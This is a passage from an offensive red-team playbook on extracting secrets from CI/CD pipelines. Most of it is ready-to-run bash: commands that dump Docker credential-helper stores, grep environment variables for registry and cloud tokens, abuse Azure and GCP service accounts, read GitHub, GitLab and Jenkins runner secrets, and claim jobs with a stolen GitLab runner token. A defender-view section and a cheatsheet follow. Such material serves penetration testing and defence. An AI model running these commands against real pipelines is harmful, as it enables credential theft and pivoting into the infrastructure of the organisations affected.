# offensive-cicd-secrets (continued - part 2)

CI/CD pipelines that build and push container images store Docker registry credentials. You extract
them from the runner filesystem, environment variables, or the Docker credential helper chain.

```bash
# Check Docker configuration for stored credentials
cat ~/.docker/config.json 2>/dev/null | jq '.'
# Look for credHelpers, credStore, and direct auths entries

# Extract from Docker credential helpers
docker-credential-gcr list 2>/dev/null
docker-credential-ecr-login list 2>/dev/null
docker-credential-desktop list 2>/dev/null

# For each credential helper, get the stored credentials
for helper in gcr ecr-login desktop secretservice pass; do
    echo "=== docker-credential-$helper ==="
    echo "" | docker-credential-$helper list 2>/dev/null | \
      jq -r 'keys[]' 2>/dev/null | while read registry; do
        echo "$registry" | docker-credential-$helper get 2>/dev/null | jq '.'
    done
done

# Check for registry tokens in environment
env | grep -iE '(DOCKER_|REGISTRY_|CR_|ACR_|ECR_|GCR_|GHCR_)' | sort

# GitHub Container Registry token -- GITHUB_TOKEN often has packages:write
echo "$GITHUB_TOKEN" | docker login ghcr.io -u USERNAME --password-stdin

# AWS ECR -- extract temporary credentials
aws ecr get-login-password --region us-east-1

# GCP Artifact Registry
gcloud auth print-access-token
```

---

## Service Connections and Runner Tokens

Cloud service connections and runner tokens provide direct pivot paths from CI/CD into infrastructure.

```bash
# Azure DevOps service connections -- credentials injected as env vars
echo "ARM_CLIENT_ID: $ARM_CLIENT_ID"
echo "ARM_CLIENT_SECRET: ${ARM_CLIENT_SECRET:0:8}..."
az login --service-principal -u "$ARM_CLIENT_ID" -p "$ARM_CLIENT_SECRET" -t "$ARM_TENANT_ID"
az role assignment list --assignee "$ARM_CLIENT_ID" --output table

# GCP service account keys on runners
find / -name "*.json" -exec grep -l "private_key_id" {} \; 2>/dev/null
gcloud auth print-access-token --impersonate-service-account=TARGET@PROJECT.iam.gserviceaccount.com

# AWS cross-account role assumption
aws sts get-caller-identity
```

Runner tokens enable job interception and rogue runner registration:

```bash
# GitHub Actions self-hosted runner credentials
cat /home/runner/.runner 2>/dev/null | jq '.'
cat /home/runner/.credentials 2>/dev/null
find / -path "*actions-runner*" -name ".runner" 2>/dev/null

# GitLab runner token extraction
grep -E '(token|url)' /etc/gitlab-runner/config.toml 2>/dev/null

# Claim jobs with a stolen GitLab runner token
curl -sS --request POST "https://gitlab.target.com/api/v4/jobs/request" \
  --form "token=RUNNER_TOKEN" --form "info[name]=rogue-runner"

# Jenkins agent secret files
find / -name "secret.key" -path "*/jenkins/*" 2>/dev/null
```

---

## Detection / Defender View

Defenders should implement these controls and monitor for these indicators:

- **Environment variable access patterns**: Alert when pipeline steps execute `env`, `printenv`, or access `/proc/self/environ` outside expected debugging contexts.
- **Outbound data exfiltration**: Monitor runner network traffic for POST requests to unknown hosts and unusual DNS query patterns.
- **Secrets access auditing**: Enable vault/secrets-manager access logs. Alert on bulk secret enumeration or access from unexpected IP ranges.
- **OIDC token claims validation**: Ensure cloud provider trust policies validate specific claims (repository, branch, environment) rather than broad organization-level trust.
- **Log sanitization**: Scan build logs for credential patterns before storage using truffleHog or detect-secrets.
- **Cache integrity**: Implement cache signing or checksums to detect poisoning.
- **Runner filesystem hygiene**: Use ephemeral runners. Scrub filesystem between jobs on persistent runners.
- **Token rotation**: Rotate runner registration tokens regularly. Monitor for unexpected runner registrations.
- **Credential scope minimization**: Apply least-privilege to all CI/CD credentials. Use short-lived tokens. Separate read and write credentials.

Key defensive controls: use OIDC with narrow claim constraints over long-lived credentials; enable audit logging on all secrets platforms; use ephemeral container-based runners; restrict secret access via environment protection rules; implement network segmentation for build environments.

---

## Engagement Cheatsheet

| Vector                        | Platform          | Access Required        | Impact                  |
|-------------------------------|-------------------|------------------------|-------------------------|
| Env var dump                  | All               | Pipeline execution     | All injected secrets    |
| Log masking bypass            | All               | Pipeline execution     | Secret values in logs   |
| Vault token reuse             | All + Vault       | Pipeline execution     | Vault secret access     |
| AWS metadata/creds            | AWS runners       | Pipeline execution     | AWS account access      |
| Azure managed identity        | Azure runners     | Pipeline execution     | Azure subscription      |
| GCP metadata/SA key           | GCP runners       | Pipeline execution     | GCP project access      |
| OIDC federation abuse         | GitHub/GitLab     | Workflow in trusted org| Cloud role assumption   |
| Build log analysis            | All               | Log read access        | Leaked credentials      |
| Cache poisoning               | GitHub/GitLab     | Cache write access     | Credential exfiltration |
| Jenkins credential dump       | Jenkins           | Script console access  | All stored credentials  |
| GitLab variable extraction    | GitLab            | API token              | Project/group secrets   |
| Docker config theft           | All               | Runner filesystem      | Registry credentials    |
| Runner token capture          | GitHub/GitLab     | Runner filesystem      | Job interception        |
| Service connection theft      | Azure DevOps      | Pipeline execution     | Cloud infra access      |
| SSM Parameter Store           | AWS               | Pipeline execution     | Stored parameters       |
| Key Vault extraction          | Azure             | Pipeline execution     | Vault secrets/keys      |

---

## Key References

- MITRE ATT&CK T1552: https://attack.mitre.org/techniques/T1552/
- OWASP Top 10 CI/CD Risks (CICD-SEC-6): https://owasp.org/www-project-top-10-ci-cd-security-risks/
- GitHub Actions Secrets Hardening: https://docs.github.com/en/actions/security-guides/using-secrets-in-github-actions
- GitLab CI/CD Variable Security: https://docs.gitlab.com/ee/ci/variables/#cicd-variable-security
- Jenkins Credentials Plugin: https://plugins.jenkins.io/credentials/
- HashiCorp Vault CI/CD Integration: https://developer.hashicorp.com/vault/tutorials/app-integration
- AWS OIDC with GitHub Actions: https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles_providers_create_oidc.html
- truffleHog: https://github.com/trufflesecurity/trufflehog
- detect-secrets: https://github.com/Yelp/detect-secrets
